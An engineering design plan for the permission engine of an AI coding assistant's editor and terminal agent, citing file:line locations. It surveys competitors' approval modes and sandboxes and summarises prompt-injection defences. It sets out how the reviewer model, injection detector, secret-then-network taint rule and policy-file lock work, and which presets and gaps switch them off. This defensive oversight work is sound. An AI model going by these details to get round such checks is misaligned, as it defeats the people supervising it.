# Permissions and safety: what is built, what others do, and one engine for both surfaces

Written 2026-12-25 against `origin/rc/2.76.0-candidate` at `bcbbd56349`. Every `file:line` below is at that commit. This is a plan: it changes no product code.

How to read the claims: "read" means I read the code at that line; "not reproduced" means I did not run it; "unverified" means I did not check it at all. Outside facts carry the URL they were read from on 2026-12-25; anything without a URL is marked.

## 1. Summary

- There is already one rules engine, `evaluateToolPolicyWithRules` (`core/tools/permissions/evaluate.ts:249`), and the terminal agent already calls it (`extensions/cli/src/permissions/coreRules.ts:455`). The drift is not two engines. It is that the terminal agent runs its own older list check first, then decides afterwards which of the engine's answers to keep, and that each caller assembles the engine's inputs by hand and leaves different ones out.
- The proposal is to move everything that decides into the engine and leave each surface with two jobs only: gather facts and show the verdict. Levels, presets and switches become tables the engine looks up, with no test of a level's or a preset's name anywhere in the decision path.
- The IDGAF preset turns off 17 of the 20 switches, the three `protect-*` ones included. Roadmap row B6 and the 2026-11-10 decision say the policy-file lock holds at the top level. I recommend the preset turn off 14 and leave `protect-policy-files`, `protect-config` and `protect-secrets` as the person's own switches, which is a change to one data set and no branch (decision D1).
- A new verdict, "needs a person", replaces four special cases (the policy-file lock at Automatic, the secret-then-network pair, the tainted session, and "access" questions). Nothing but a person can answer it: no level, reviewer, loop, timer or hook.
- Every verdict carries the ordered list of steps that produced it, so the prompt, `permissions list`, the audit view and a new `permissions explain` all read the same record.

## 2. The code as built

### 2.1 The pieces

| Piece                   | Where                                                                                                                                                       | Notes                                                                                                                                                                       |
| ----------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Areas and levels        | `core/tools/permissions/policy.ts:29`, `:64`, `:72`                                                                                                         | Five areas (context, tools, edits, plan, questions) plus an optional Web level. Levels are manual, cautious, automatic, permissive, idgaf, and delegate for Questions only. |
| Defaults                | `policy.ts:295`                                                                                                                                             | context permissive, tools cautious, edits manual, plan cautious, questions cautious.                                                                                        |
| Switches                | `policy.ts:114` to `:258`                                                                                                                                   | 20 built-in rules. Absent means on, except the two opt-in ones (`policy.ts:590`).                                                                                           |
| Presets                 | `policy.ts:306`, `core/tools/permissions/safetyDegrees.ts:48`, `:81`                                                                                        | Careful, Accept edits, Hands off, Reviewer, IDGAF. A preset sets the levels and a "safety degree"; IDGAF's degree is `none`, an empty list of checks left on.               |
| Switches no preset sets | `policy.ts:600`                                                                                                                                             | `check-shell-commands`, `ask-runtime-writes`, `steer-repeated-calls`. So a preset sets 17.                                                                                  |
| Rules                   | `core/tools/permissions/decide.ts:101`, `:176`                                                                                                              | Never, Ask, Always and floor rules. Deny beats ask beats allow whatever the order written.                                                                                  |
| Reviewer                | `core/tools/permissions/auto/handler.ts:155`                                                                                                                | Runs the engine first and only weighs a call the engine left open.                                                                                                          |
| Taint                   | `core/tools/permissions/taint/taintRule.ts:74`, `:136`                                                                                                      | Tainted-session rule (a setting) and the secret-read-then-network pair (follows `protect-secrets`).                                                                         |
| Web                     | `core/tools/permissions/webPolicy.ts:304`, `:770`                                                                                                           | Its own level ladder with `off` and `listed`.                                                                                                                               |
| Hooks                   | `extensions/cli/src/hooks/`, `extensions/cli/src/stream/toolHooks.ts:29`                                                                                    | Terminal agent only. A search of `core`, `gui/src` and `extensions/vscode/src` for `PreToolUse`, `HookService` and `runHooks` found nothing.                                |
| Spotlighting            | `core/tools/permissions/spotlight.ts:86`, `core/tools/implementations/fetchUrlContent.ts:99`, `:128`                                                        | Read from `experimental.spotlightUntrusted`. The reconcile note says it is still off by default against the 2026-11-15 decision; I did not re-check the default.            |
| Injection detector      | `core/tools/permissions/injection.ts:137`, `:248`                                                                                                           | Flags instruction-like text in tool output.                                                                                                                                 |
| Secret scan             | `core/util/secretScan/scan.ts:199`                                                                                                                          | Not traced further here.                                                                                                                                                    |
| Settings form           | `gui/src/components/PolicyControls/` (`PolicyControls.tsx`, `PresetSelect.tsx`, `BuiltinRulesCard.tsx`, `PlansAndQuestions.tsx`, `DecisionTimerCard.tsx`)   | Listed, not read line by line.                                                                                                                                              |
| Permissions page        | `gui/src/pages/config/sections/permissions/` (`PermissionsSection.tsx`, `RuleList.tsx`, `RuleTester.tsx`, `FirstRunOverview.tsx`, `AuditOverviewPanel.tsx`) | Listed, not read line by line.                                                                                                                                              |
| `permissions list`      | `extensions/cli/src/commands/permissions.ts`, `permissionsBuiltins.ts`, registered at `extensions/cli/src/index.ts:443`                                     | `audit` is at `index.ts:520`.                                                                                                                                               |

### 2.2 Every decision point: the engine (both surfaces reach these)

Order is the order the code applies them. "Switch" is the built-in rule that turns the step off.

| #   | Step                                         | Where                                        | Outcome                                                                                                                                          | Switch or level that changes it                                                  |
| --- | -------------------------------------------- | -------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------ | -------------------------------------------------------------------------------- |
| E1  | Unknown tool                                 | `evaluate.ts:645`                            | The base policy is returned unchanged                                                                                                            | none                                                                             |
| E2  | The tool's own check                         | `evaluate.ts:659`                            | Allow, ask or refuse from `evaluateToolCallPolicy`                                                                                               | `ask-outside-paths` (`:658`)                                                     |
| E3  | Safety floor                                 | `evaluate.ts:615` to `:639`                  | Floor off: a refusal becomes an ask. Floor on: a command it cannot see through is refused                                                        | `refuse-dangerous-commands`                                                      |
| E4  | Hidden program name, environment assignment  | `evaluate.ts:699` to `:704`                  | Ask (as a protected hit)                                                                                                                         | only while the floor is on                                                       |
| E5  | Private or local URL, changed MCP definition | `evaluate.ts:685`, `:695`                    | Ask                                                                                                                                              | `approve-mcp-tools` for the second                                               |
| E6  | Protected paths                              | `evaluate.ts:504`, `approval.ts:69`          | Ask                                                                                                                                              | `protect-secrets`, `protect-config`, `protect-network-paths`, `no-fetch-and-run` |
| E7  | Are the person's rules read                  | `evaluate.ts:718` to `:720`                  | Off when `apply-rules` is off or the call's level is `idgaf`. Always rules are still read (`:756`)                                               | `apply-rules`; a test of the level name                                          |
| E8  | Floor rules                                  | `evaluate.ts:721` to `:747`                  | Refuse                                                                                                                                           | E7                                                                               |
| E9  | Deny rule                                    | `decide.ts:180`                              | Refuse                                                                                                                                           | E7                                                                               |
| E10 | Tool off, or floor refusal                   | `decide.ts:188`                              | Refuse                                                                                                                                           | none                                                                             |
| E11 | Protected hit                                | `decide.ts:198`                              | Ask                                                                                                                                              | E6 switches                                                                      |
| E12 | Ask rule                                     | `decide.ts:206`                              | Ask                                                                                                                                              | E7                                                                               |
| E13 | Allow rule                                   | `decide.ts:214`                              | Allow, unless the area is Manual                                                                                                                 | level manual                                                                     |
| E14 | The level loosens an open ask                | `decide.ts:223`, `approval.ts:181` to `:216` | Allow at permissive and idgaf. A read outside the workspace still asks (`approval.ts:199`). A hidden command is not loosened (`evaluate.ts:763`) | level; `approval.ts:206` tests the level name to pick the reason                 |
| E15 | Manual                                       | `decide.ts:230`, `approval.ts:224`           | Ask, edits excluded                                                                                                                              | level manual                                                                     |
| E16 | Trusted fetch host                           | `evaluateExtras.ts:86`                       | Allow                                                                                                                                            | the person's trusted domains                                                     |
| E17 | PowerShell profile write                     | `evaluate.ts:458` to `:488`                  | Refuse at Automatic only                                                                                                                         | `protect-config`; tests `level !== "automatic"` (`:466`)                         |
| E18 | Policy-file lock                             | `evaluate.ts:410` to `:445`                  | Ask; refuse at Automatic (`:437`)                                                                                                                | `protect-policy-files` (`:416`); a test of the level name                        |
| E19 | Run-time write target                        | `evaluate.ts:374` to `:401`                  | Ask                                                                                                                                              | `ask-runtime-writes` (opt-in)                                                    |
| E20 | Tainted session                              | `taint/taintRule.ts:74`                      | An allow becomes an ask                                                                                                                          | the tainted-session setting                                                      |
| E21 | Web area                                     | `webPolicy.ts:770`, `:304`, `:435`           | Allow, ask or refuse by the Web level                                                                                                            | Web level; `refuse-unsafe-urls` (`:713`); a `case "idgaf"`                       |
| E22 | Secret read then network                     | `taint/taintRule.ts:136` to `:181`           | An allow becomes an ask, and an ask becomes the person's                                                                                         | `protect-secrets` (`:145`)                                                       |
| E23 | Exemption notes                              | `evaluateExtras.ts:42`                       | Annotates only                                                                                                                                   | none                                                                             |
| E24 | Shell hints                                  | `evaluate.ts:309` to `:342`                  | A certain finding refuses; a warning asks                                                                                                        | `check-shell-commands` (opt-in)                                                  |
| E25 | Plan mode hold                               | `evaluate.ts:283` to `:300`                  | An allow that is not read-only waits                                                                                                             | `hold-plan-mode`                                                                 |
| E26 | Reviewer: what it may not touch              | `auto/handler.ts:133`, `:189` to `:254`      | Refusals and final sources come back unchanged; run-a-download is refused at Automatic (`:209`); a tainted sink is the person's (`:220`)         | level automatic                                                                  |
| E27 | Reviewer: text addressed to it               | `auto/handler.ts:264`                        | Ask, or refuse when headless                                                                                                                     | none                                                                             |
| E28 | Reviewer: unavailable or guidance refused    | `auto/handler.ts:275` to `:297`              | Ask, or refuse when headless                                                                                                                     | none                                                                             |
| E29 | Question routing                             | `policy.ts:769` to `:798`                    | Person or agent                                                                                                                                  | Questions level; `youDecide`, `agentDecides`                                     |
| E30 | Plan handoff                                 | `policy.ts:828`                              | Go or wait                                                                                                                                       | Plan level; `plan-keeps-checks`                                                  |
| E31 | MCP elicitation                              | `core/context/mcp/mcpElicitation.ts:269`     | Not shown at Delegate                                                                                                                            | Questions level                                                                  |

### 2.3 Decision points only the editor has

| #   | Step                                        | Where                                                        | Outcome                                                                                                                                                         |
| --- | ------------------------------------------- | ------------------------------------------------------------ | --------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| I1  | Withheld tool (prompt cache warm)           | `core/core.ts:3103`                                          | Refuse                                                                                                                                                          |
| I2  | Edit tools, up front                        | `gui/src/redux/thunks/evaluateToolPolicies.ts:179` to `:223` | The engine is asked with a base of "allow". Only a refusal, `protected-path` or `plan-mode` comes back; anything else is "allow" and the diff review is the ask |
| I3  | Rules check timed out or failed, edit       | `evaluateToolPolicies.ts:194`, `:209`, `:218`                | Waits for the person                                                                                                                                            |
| I4  | Rules check timed out or failed, other tool | `evaluateToolPolicies.ts:247`, `:258`                        | Refused                                                                                                                                                         |
| I5  | Clamp against the tool setting              | `evaluateToolPolicies.ts:267` to `:283`                      | An engine "allow" over a base "ask" is kept only for the sources `allow-rule`, `permissive`, `idgaf`, `trusted-host`                                            |
| I6  | Which calls go to the reviewer              | `evaluateToolPolicies.ts:349` to `:370`                      | A second copy of the reviewer's "final sources" list                                                                                                            |
| I7  | "Allow once" after a reviewer refusal       | `evaluateToolPolicies.ts:380`                                | Allow, source `once`                                                                                                                                            |
| I8  | Reviewer timed out or failed                | `evaluateToolPolicies.ts:411`, `:419`                        | Waits for the person                                                                                                                                            |

### 2.4 Decision points only the terminal agent has

| #   | Step                              | Where                                                                                       | Outcome                                                                                                                                            |
| --- | --------------------------------- | ------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------- |
| C1  | Which tools are offered           | `extensions/cli/src/stream/handleToolCalls.ts:574` to `:616`                                | A tool its own lists exclude is not offered; an "ask" tool is offered headless unless Plan mode or the legacy variable                             |
| C2  | PreToolUse hook blocks            | `extensions/cli/src/stream/toolHooks.ts:39`                                                 | Refuse, with the hook's reason                                                                                                                     |
| C3  | Hook changes the arguments        | `toolHooks.ts:44` to `:60`                                                                  | Re-validated; refused if the tool rejects them                                                                                                     |
| C4  | Hook failure on a blocking event  | `extensions/cli/src/hooks/hookRunner.ts:465` to `:478`                                      | Refuse (fails closed) unless the hook says `onError: "allow"`                                                                                      |
| C5  | Mode role table                   | `extensions/cli/src/stream/streamChatResponse.helpers.ts:927`                               | Refuse                                                                                                                                             |
| C6  | Withheld tool                     | `streamChatResponse.helpers.ts:943`                                                         | Refuse                                                                                                                                             |
| C7  | The agent's own lists             | `extensions/cli/src/permissions/permissionChecker.ts:257` to `:323`                         | First matching policy wins, in list order; default ask                                                                                             |
| C8  | Own lists not read                | `extensions/cli/src/permissions/coreRules.ts:582` to `:609`                                 | With `apply-rules` off or the level `idgaf`, an own ask or exclude becomes allow, except a structural limit. Tests the level name (`:588`)         |
| C9  | Web fetch default                 | `streamChatResponse.helpers.ts:970`, `extensions/cli/src/permissions/headlessPolicy.ts:105` | Allow can become ask                                                                                                                               |
| C10 | Hook asks for allow or ask        | `streamChatResponse.helpers.ts:893` to `:901`, `:979`                                       | A hook's allow turns an own "ask" into "allow"; a hook's ask turns "allow" into "ask"; an exclude stands                                           |
| C11 | The engine                        | `streamChatResponse.helpers.ts:997`, `coreRules.ts:351`                                     | Section 2.2                                                                                                                                        |
| C12 | Is the engine consulted at all    | `coreRules.ts:336`, `:365`                                                                  | Skipped when there are no rules, no reviewer, no levels and no taint                                                                               |
| C13 | Which engine answers are kept     | `coreRules.ts:616` to `:643`                                                                | At the default levels with no rules and no reviewer, an engine "ask" is dropped unless its source is on a list of eight; an engine "allow" is kept |
| C14 | The engine threw                  | `streamChatResponse.helpers.ts:786` to `:804`                                               | Ask; but allow when no safety check is on                                                                                                          |
| C15 | Engine allow against a hook's ask | `streamChatResponse.helpers.ts:1004`                                                        | The hook's ask wins                                                                                                                                |
| C16 | Loop holds an ask                 | `streamChatResponse.helpers.ts:1022`, `:1056`                                               | Held as a question                                                                                                                                 |
| C17 | Headless ask                      | `streamChatResponse.helpers.ts:1027`, `:1061`                                               | Refuse, with how to allow it (`headlessPolicy.ts:51`)                                                                                              |
| C18 | Timed ask                         | `streamChatResponse.helpers.ts:841` to `:864`                                               | The timer can resolve an ask                                                                                                                       |
| C19 | `--auto` and `--auto-review`      | `extensions/cli/src/permissions/policyLevels.ts:187` to `:198`, `:228` to `:243`            | `--auto` is the IDGAF preset for the run; `--auto-review` raises cautious to automatic                                                             |
| C20 | Legacy headless allow             | `headlessPolicy.ts:33`, `:36`                                                               | `CONTINUOUS_HEADLESS_LEGACY_ALLOW` restores the old allow-all                                                                                      |

### 2.5 Where the two surfaces disagree

Read in code, not reproduced by running, unless a row says otherwise.

| #   | Subject                             | Editor                                                                                                                         | Terminal agent                                                                                        | Why it matters                                                                                                                                                                                                                                                                                               |
| --- | ----------------------------------- | ------------------------------------------------------------------------------------------------------------------------------ | ----------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| X1  | Rule matching                       | One matcher: deny, then ask, then allow (`decide.ts:145`)                                                                      | Its own matcher first, first match in list order (`permissionChecker.ts:267`), then the engine        | The same three lists can give a different answer by order alone                                                                                                                                                                                                                                              |
| X2  | An engine ask at the default levels | Applied                                                                                                                        | Dropped unless its source is on the kept list (`coreRules.ts:639`)                                    | A new engine step that asks is silently not applied in `cn` until someone adds its source to the list. The list is a third copy of "which sources are final" (see E26, I6)                                                                                                                                   |
| X3  | Engine inputs                       | Passes `largeChangeLines`, `permissionSources`, `web` (`core.ts:3144` to `:3164`)                                              | Passes `web`; not `largeChangeLines` or `permissionSources` (`coreRules.ts:455` to `:472`)            | In `cn`, `ask-large-change` cannot use the person's own line count, and a reason cannot name the file a rule came from                                                                                                                                                                                       |
| X4  | Engine inputs on the reviewer path  | The reviewer's own engine call passes none of `largeChangeLines`, `permissionSources`, `web` (`auto/handler.ts:160` to `:176`) | Same function                                                                                         | The check run before the reviewer is not the check run without it                                                                                                                                                                                                                                            |
| X5  | The engine fails                    | Refuse for a tool, wait for an edit (I3, I4)                                                                                   | Ask, or allow when no check is on (C14)                                                               | Three behaviours for one failure                                                                                                                                                                                                                                                                             |
| X6  | Edits                               | Only refusal, `protected-path` and `plan-mode` hold an edit up front (I2)                                                      | An edit is a call like any other                                                                      | An engine ask with source `floor` (the policy-file lock, `evaluate.ts:442`), `ask-rule`, `manual`, `tainted-session` or `secret-egress` falls through to "allow" at `evaluateToolPolicies.ts:222`. Whether the diff review that follows is an adequate ask for a policy file needs a test; I did not run one |
| X7  | Hooks                               | None                                                                                                                           | PreToolUse, PostToolUse, failure hooks                                                                | A person's hook that blocks `rm` protects `cn` and not the editor                                                                                                                                                                                                                                            |
| X8  | Who may loosen                      | Clamp by source list (I5)                                                                                                      | A hook's allow (C10), then `keepCoreVerdict` (C13)                                                    | Two rules for when an allow may override an ask                                                                                                                                                                                                                                                              |
| X9  | Run-wide override                   | None: levels come from the form                                                                                                | `--auto`, `--auto-review`, `--safe`, the legacy variable (C19, C20)                                   | The mode is a second source of levels that only `cn` has                                                                                                                                                                                                                                                     |
| X10 | Question types                      | `policy.ts:93` has six, without `access`                                                                                       | `extensions/cli/src/tools/askQuestion.ts:18` and `core/util/loopMode.ts:83` have seven, with `access` | Section 2.7                                                                                                                                                                                                                                                                                                  |
| X11 | The shell a command is read in      | `executionShell(remoteName)` (`core.ts:3137`)                                                                                  | `resolveShell()` (`coreRules.ts:469`)                                                                 | Expected to differ; listed so the shared fact builder keeps both                                                                                                                                                                                                                                             |
| X12 | Where "Always" is saved             | `core/tools/permissions/addRule.ts:30` (config.yaml `toolPermissions`, per the comments at `decide.ts:75`)                     | `extensions/cli/src/permissions/policyWriter.ts` (permissions.yaml)                                   | Two files and two grammars for one button. Not traced end to end                                                                                                                                                                                                                                             |
| X13 | Audit record                        | Written in the core handler (`core.ts:3181`)                                                                                   | `recordCliDecision` (`streamChatResponse.helpers.ts:885`)                                             | Two writers of one trail                                                                                                                                                                                                                                                                                     |
| X14 | Trusted MCP server                  | From the loaded config (not traced)                                                                                            | `mcpServers: trusted` in permissions.yaml (`coreRules.ts:477`)                                        | Two places to mark trust                                                                                                                                                                                                                                                                                     |
| X15 | Tool offering                       | By tool settings and mode (not traced)                                                                                         | Filtered by the own lists before the model sees them (C1)                                             | An excluded tool is invisible in `cn` and refused in the editor                                                                                                                                                                                                                                              |

### 2.6 The IDGAF preset and row B6

- The preset's levels are `idgaf` on context, tools and edits, `permissive` on plan and the default on questions (`policy.ts:353` to `:366`), and its safety degree is `none` (`policy.ts:357`), which `safetyDegrees.ts:52` defines as no check on. With 20 switches and three that no preset sets, that is 17 turned off, among them `protect-policy-files`, `protect-config` and `protect-secrets`.
- The code says so on purpose: "Rules with no switch. None remain" (`policy.ts:260` to `:269`), and the lock's comment says "only its own switch, `protect-policy-files`, turns it off" (`evaluate.ts:403` to `:409`).
- Row B6 (roadmap, branch `plans/roadmap-reconcile-2026-12-24`) says the permission and policy files are a locked floor: asked below Automatic, refused at Automatic and at the top level, with no setting that disables it. `plans/policy-areas.md:249` records the 2026-11-10 decision that the files the product loads as hooks, rules or settings join that lock, and `:259` lists the lock among four things that still bind at IDGAF. `:250` adds that IDGAF is never read from disk; `normalizeLevels` (`policy.ts:509`) accepts a stored `idgaf`, and I did not find where a stored one is dropped (unverified).
- The reconcile note lists this under "Decisions the code has made or contradicts".
- The engine also tests a level's name in these places: `evaluate.ts:720`, `evaluate.ts:437` and `:466` (automatic), `approval.ts:206`, `webPolicy.ts:435`, `coreRules.ts:588`, and the reviewer at `auto/handler.ts:194` (which tests the source `idgaf`). Each is a branch of the kind the owner's rule forbids for IDGAF.

### 2.7 "Access" questions

- `core/util/loopMode.ts:82` and `core/index.d.ts:782` define seven question types, `access` first. `policy.ts:90` to `:100` defines six without it.
- `questionTypes` (`policy.ts:488` to `:493`) filters a saved list against the six, so `youDecide: [access]` becomes an empty list and no problem is reported, although `normalizePolicy` reports every other unusable value.
- `questionDecider` (`policy.ts:781` to `:787`): at Permissive and Automatic an unknown type goes to the agent unless it is on the person's own `youDecide` list, which `access` can never be. So the agent answers an access question, blocking or not; the kind of question is not an input to the function at all.
- Roadmap row CO7 asks for the default `youDecide` list to be a floor at those levels and for `access` to be always asked. Its 2026-12-24 note says commit `206bf1a1ea` decided the opposite for the first half on purpose.

### 2.8 What the three unmerged branches change

- `origin/fix/permission-defaults-and-dead-rules`: "Check shell commands" off in `cn` and Loop checks unless turned on (R2); no "Always allow" offered for a command whose saved rule could never match (B97); `audit suggest` names the level to raise (B71); a tainted session asks before writing an instruction or rules file (X25). 30 files.
- `origin/feat/permissions-rules-visible`: shows what the permission settings remove and where a switch was set (B60, B88): `core/tools/permissions/removals.ts`, `RemovedProtections.tsx`, a "why" line in the `cn` prompt. 24 files.
- `origin/feat/hooks-failures-args-docs`: failed hooks are reported to the person, the Claude Code exec form is finished, and there is a `docs/cli/hooks.mdx`. 20 files, all under `extensions/cli/src/hooks` and docs.

The slices in section 6 assume all three merge first. None of them touches the shape of the engine.

## 3. What others do

### 3.1 Claude Code

- Six modes: default, acceptEdits, plan, auto, dontAsk, bypassPermissions. Deny rules block in every mode, bypass included; allow rules have no effect in bypass. <https://code.claude.com/docs/en/permission-modes>
- Rules are `Tool` or `Tool(specifier)`, evaluated deny, then ask, then allow; specificity does not change the order. A deny at any settings level cannot be allowed at another. <https://code.claude.com/docs/en/permissions>
- Settings precedence, highest first: managed, command line, project local, project shared, user. List keys merge. `defaultMode` of `auto` or `bypassPermissions` does not take effect from project settings. Project allow rules wait for workspace trust; deny and ask apply at once. <https://code.claude.com/docs/en/settings>
- Hooks: PreToolUse returns allow, deny, ask or defer; deny wins over ask over allow. A hook's allow does not skip deny or ask rules. Failures and timeouts fail open unless the hook sets `onFailure: "block"`. <https://code.claude.com/docs/en/hooks>
- Auto mode: rules first, then read-only actions and working-directory edits are approved, and everything else goes to a classifier model. A failed or unparseable classifier answer blocks. Three blocks in a row or twenty in total pause auto mode and prompting resumes. <https://code.claude.com/docs/en/permission-modes>
- Protected directories and files (`.git`, `.vscode`, `.idea`, `.husky`, `.claude`, shell rc files, `.npmrc`, `.mcp.json` and more): a write is prompted in default and acceptEdits, sent to the classifier in auto, denied in dontAsk, and allowed in bypass. Allow rules do not pre-approve them. Even in bypass, explicit ask rules and removal of a critical path still prompt. <https://code.claude.com/docs/en/permission-modes>
- Sandbox: off by default, described as not a security boundary, covers shell commands only; file tools, hooks and local MCP servers run outside it. macOS uses Seatbelt, Linux and WSL2 use bubblewrap; there is no native Windows sandbox. If it cannot start, commands run unsandboxed unless `sandbox.failIfUnavailable` is set. <https://code.claude.com/docs/en/sandboxing>, <https://code.claude.com/docs/en/sandbox-setup>
- Anthropic reports that sandboxing reduced permission prompts by 84 percent in internal use. <https://www.anthropic.com/research/claude-code-sandboxing>

### 3.2 Codex CLI

- Approval policy and sandbox are two separate settings. Policies today: `on-request`, `never`, or a granular table; one older value is no longer supported and another is deprecated. An `approvals_reviewer` can route prompts to a reviewer agent without changing the sandbox. <https://learn.chatgpt.com/docs/config-file/config-reference>
- Sandbox modes: `read-only`, `workspace-write`, `danger-full-access`. Network is off by default. Inside a writable root, `.git`, `.codex`, `.agents` and `.aws` stay read-only. The default preset pairs `workspace-write` with `on-request`. <https://learn.chatgpt.com/docs/agent-approvals-security>
- macOS: Seatbelt. Linux and WSL2: bubblewrap plus seccomp, with Landlock called legacy. <https://learn.chatgpt.com/docs/sandboxing>, <https://github.com/openai/codex/blob/main/codex-rs/linux-sandbox/README.md>
- Windows has three native implementations: MXC (Microsoft Execution Containers, recommended, no admin setup, needs Windows 11 24H2 build 26100.9278 or 25H2 build 26200.9278), an elevated legacy one (dedicated low-privilege users and firewall rules) and an unelevated legacy one (a restricted token plus ACLs, weaker network isolation). <https://learn.chatgpt.com/docs/windows/windows-sandbox>

### 3.3 Cursor

The Cursor documentation now redirects to `docs.grok.com` and the product is named Grok Build there.

- Three run modes: Auto-review (the default), Allowlist, Run Everything. In Auto-review an allowlisted call runs unsandboxed, other shell commands run in the sandbox where possible, and the rest go to a classifier. The page says Auto-review is not a security boundary. <https://docs.grok.com/build/agents-window/agent/security/run-modes.md>
- There is no denylist. Allowlists are prefix matches for commands and `server:tool` for MCP. A team setting overrides the project file, which overrides the editor's settings. <https://docs.grok.com/build/agents-window/reference/permissions.md>
- Sandbox: Seatbelt on macOS; Landlock and seccomp on Linux with a bubblewrap fallback; on Windows the Linux sandbox runs inside WSL2 and a native one is described as in progress. <https://docs.grok.com/build/agents-window/agent/security/run-modes.md>, <https://cursor.com/en-US/blog/agent-sandboxing>
- The vendor reports sandboxed agents stop 40 percent less often. <https://cursor.com/en-US/blog/agent-sandboxing>
- Hooks return allow, deny or ask; deny wins over ask over allow; there are machine-wide hook files for managed devices. <https://docs.grok.com/build/agents-window/hooks.md>

### 3.4 Gemini CLI

- Approval modes: default, auto_edit, plan, and a most permissive mode that can only be set by a flag, never from settings, and that an administrator can disable. <https://raw.githubusercontent.com/google-gemini/gemini-cli/main/docs/reference/configuration.md>
- A policy engine of TOML rules with a tool name, argument pattern or command prefix, a decision (allow, deny, ask_user), a priority and the modes it applies in. The highest-priority match wins. Rules come in tiers (default, extension, workspace, user, admin). `ask_user` becomes deny when nobody can be asked. <https://raw.githubusercontent.com/google-gemini/gemini-cli/main/docs/reference/policy-engine.md>
- Trusted folders: an untrusted folder's project settings, MCP servers and custom commands are not loaded. <https://raw.githubusercontent.com/google-gemini/gemini-cli/main/docs/cli/trusted-folders.md>
- Sandbox: Seatbelt profiles on macOS, Docker or Podman, gVisor, and a Windows native mode that uses `icacls` to set a Low integrity level on writable paths; those changes persist after the session. <https://raw.githubusercontent.com/google-gemini/gemini-cli/main/docs/cli/sandbox.md>
- Project hooks are fingerprinted and a changed hook is treated as untrusted. <https://raw.githubusercontent.com/google-gemini/gemini-cli/main/docs/hooks/index.md>

### 3.5 Prompt-injection guidance

- Spotlighting (Hines et al.): three ways to mark untrusted text, delimiting, datamarking and encoding. The paper reports attack success falling from above 50 percent to below 2 percent; delimiting alone roughly halves it and is defeated once the attacker knows the delimiter; datamarking took one summarisation case from about 50 percent to 3.10 percent. The test set was 1000 synthetic documents with a simple payload. <https://arxiv.org/html/2403.14720>
- OWASP LLM01 (prompt injection) mitigations: constrain behaviour, validate output formats, filter input and output, least privilege, human approval for high-risk actions, segregate and identify external content, adversarial testing. <https://genai.owasp.org/llmrisk/llm01-prompt-injection/>
- OWASP LLM06 (excessive agency): minimise extensions and their functions, avoid open-ended extensions such as "run a shell command", minimise permissions, require user approval, complete mediation, and log. <https://genai.owasp.org/llmrisk/llm062025-excessive-agency/>
- The lethal trifecta: access to private data, exposure to untrusted content, and a way to communicate outside. <https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/>
- Agents Rule of Two (Meta): an agent should hold no more than two of untrusted input, access to sensitive data, and the ability to change state or communicate outside; all three needs a human in the loop. <https://ai.meta.com/blog/practical-ai-agent-security/>
- CaMeL: control flow is taken from the trusted request so untrusted data cannot change it, and capabilities are checked at each tool call. It solved 77 percent of AgentDojo tasks against 84 percent undefended. <https://arxiv.org/abs/2503.18813>
- MCP specification, tools page, version 2026-07-28: "there SHOULD always be a human in the loop with the ability to deny tool invocations" (section 1, "User Interaction Model"); clients SHOULD prompt for confirmation on sensitive operations, show tool inputs before calling the server, validate tool results before passing them to the model, set timeouts and log tool use (section 8, "Security Considerations"); and clients MUST treat tool annotations as untrusted unless they come from a trusted server (section 5.1). Read through the `primarysource` MCP specification index at commit `5f5440bb26a6`.

### 3.6 What to take from it

1. Everyone has ended at the same order: deny, then ask, then allow, with protections that an allow cannot pre-approve. Ours matches (`decide.ts:176`). Keep it and make it the only order.
2. Approval and containment are separate axes in every product that has both. Ours reserves `sandbox:` beside `levels` for this reason (`plans/policy-areas.md:233`). Keep them apart: a sandbox is a fact the engine reads, never a level.
3. Nobody lets a project file loosen. Claude Code ignores the two widest modes from project settings; Gemini's widest mode is flag-only; ours strips untrusted loosening (`core/tools/permissions/trust.ts:61`) and row B6 limits allow rules to the person's own file.
4. The most permissive mode still has a floor in every product read here: deny rules and critical-path removal in Claude Code, read-only `.git` inside a writable workspace in Codex. A top level with no floor at all is the outlier.
5. Reviewers fail closed and have a cap. Ours does both (E27, E28, the refusal cap in `plans/policy-areas.md:203`).
6. Our hooks fail closed on a blocking event and Claude Code's fail open by default. Ours is the safer default; keep it.
7. The prompt count is the usability measure vendors publish (84 percent, 40 percent). We have an audit trail that can produce the same number per session; section 5.6 uses it.

## 4. Proposed design

### 4.1 One engine, two adapters

```
 editor (gui -> core handler)         terminal agent (cn)
        |                                     |
   gatherFacts(editor)                  gatherFacts(cli)
        \                                     /
         \-----------> decideCall(facts, policy) <----- reviewer, hooks
                              |
                           Verdict { outcome, by, steps[] }
                              |
        /---------------------+----------------------\
   render prompt          audit record           tool result text
```

- `decideCall` is the only function that returns allow, ask, needs-a-person or refuse. It lives in `core/tools/permissions/engine/`. `evaluateToolPolicyWithRules` becomes its body, step by step, across the slices.
- A surface supplies **facts** and nothing else: the call, the resolved paths, the shell, the workspace folders, who is present (a person, a loop, nobody), the session's taint, and the containment the command will run under. One builder, `gatherFacts`, has a required field for each fact, so a caller that leaves one out fails the type check. That closes X3 and X4.
- The terminal agent's own lists (permissions.yaml `allow`, `ask`, `exclude`, the `--allow`, `--ask`, `--exclude` flags) are compiled into engine rules with an origin of `cli-file` or `cli-flag`. `checkToolPermission` stays only to answer "which tools are offered" (C1) until that too reads the engine. `liftAtIdgaf`, `keepCoreVerdict` and `permissionAfterHook` are deleted. That closes X1, X2 and X8.
- Hooks and the reviewer are steps inside the engine, called through an interface the surface provides. A surface with no hooks provides none.
- A run-wide flag such as `--auto` is a preset applied to the session's policy before the engine runs (it already is: `policyLevels.ts:187`). The mode is never an engine input.

### 4.2 Data model

**Levels are rows.** The engine reads the columns; it never compares a level's name.

| Level      | Open call              | Never and Ask rules read | Always rules read | Timer may answer an ask |
| ---------- | ---------------------- | ------------------------ | ----------------- | ----------------------- |
| manual     | ask                    | yes                      | no                | no                      |
| cautious   | tool's own             | yes                      | yes               | as the timer is set     |
| automatic  | reviewer               | yes                      | yes               | as the timer is set     |
| permissive | run                    | yes                      | yes               | as the timer is set     |
| idgaf      | run                    | no                       | yes               | as the timer is set     |
| delegate   | agent (Questions only) | not applicable           | not applicable    | not applicable          |

